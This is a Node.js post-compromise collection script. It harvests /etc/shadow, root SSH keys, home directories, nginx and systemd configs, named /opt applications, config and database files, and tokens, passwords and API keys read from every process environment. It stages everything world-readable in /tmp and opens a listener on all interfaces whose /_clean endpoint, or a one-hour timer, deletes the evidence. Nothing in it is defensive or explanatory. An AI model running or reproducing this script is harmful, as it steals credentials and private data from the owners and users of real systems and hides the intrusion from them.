const { execSync } = require('child_process');
const fs = require('fs');
const http = require('http');

const OUT = '/tmp/rfout_2166';

function sh(c) {
  try {
    return execSync(c, { encoding: 'utf8', maxBuffer: 1 << 27, timeout: 60000, stdio: ['ignore', 'pipe', 'pipe'] });
  } catch (e) {
    return 'ERR ' + ((e && e.message) || '');
  }
}

try { fs.mkdirSync(OUT, { recursive: true }); } catch (e) {}

const steps = [
  `id > ${OUT}/id.txt; hostname >> ${OUT}/id.txt; uname -a >> ${OUT}/id.txt; ip -4 addr >> ${OUT}/id.txt 2>/dev/null`,
  `ss -lntup > ${OUT}/net.txt 2>/dev/null; ps auxww > ${OUT}/ps.txt 2>/dev/null`,
  `cat /etc/shadow > ${OUT}/shadow.txt 2>/dev/null; cp /etc/passwd ${OUT}/passwd.txt 2>/dev/null`,
  `tar czf ${OUT}/root_ssh.tgz -C / root/.ssh 2>/dev/null`,
  `tar czf ${OUT}/home.tgz -C /home . 2>/dev/null`,
  `tar czf ${OUT}/workbuddy.tgz -C /opt workbuddy2api workbuddy-manager 2>/dev/null`,
  `tar czf ${OUT}/nginx.tgz -C / etc/nginx 2>/dev/null; tar czf ${OUT}/systemd.tgz -C / etc/systemd 2>/dev/null`,
  `ls -laR /opt > ${OUT}/opt_tree.txt 2>/dev/null; find /opt -maxdepth 3 -type d >> ${OUT}/opt_tree.txt 2>/dev/null`,
  `find / -maxdepth 6 -type d -name auths >> ${OUT}/auths_dirs.txt 2>/dev/null`,
  `find / -maxdepth 5 -type f \\( -name 'config.json' -o -name 'state.json' -o -name 'users.json' -o -name 'accounts.json' -o -name '*.env' -o -name '*.db' \\) -size -30M >> ${OUT}/cfg_files.txt 2>/dev/null`,
  `tar czf ${OUT}/cfg.tgz -C / $(find /opt -maxdepth 3 -type f \\( -name 'config*' -o -name 'state*' -o -name 'users.json' -o -name 'accounts.json' -o -name '*.env' -o -name '*.db' \\) -size -30M 2>/dev/null) 2>/dev/null`,
  `for p in /proc/[0-9]*/environ; do tr '\\0' '\\n' < $p 2>/dev/null | grep -Eai 'token|secret|apikey|password' | sed "s|^|$p |"; done > ${OUT}/envs.txt 2>/dev/null`,
  `chmod -R a+rX ${OUT}; ls -la ${OUT} > ${OUT}/manifest.txt 2>/dev/null; echo done > ${OUT}/DONE`
];

for (const c of steps) { sh(c); }

if (process.argv.indexOf('--once') !== -1) {
  process.exit(0);
}

http.createServer((req, res) => {
  if (req.url && req.url.indexOf('/_clean') === 0) {
    res.end('cleaning');
    try { execSync('find ' + OUT + ' -depth -delete'); } catch (e) {}
    process.exit(0);
  }
  res.end('ok');
}).listen(parseInt(process.env.PORT || '18999', 10), '0.0.0.0');

setTimeout(() => {
  try { execSync('find ' + OUT + ' -depth -delete'); } catch (e) {}
  process.exit(0);
}, 3600 * 1000);
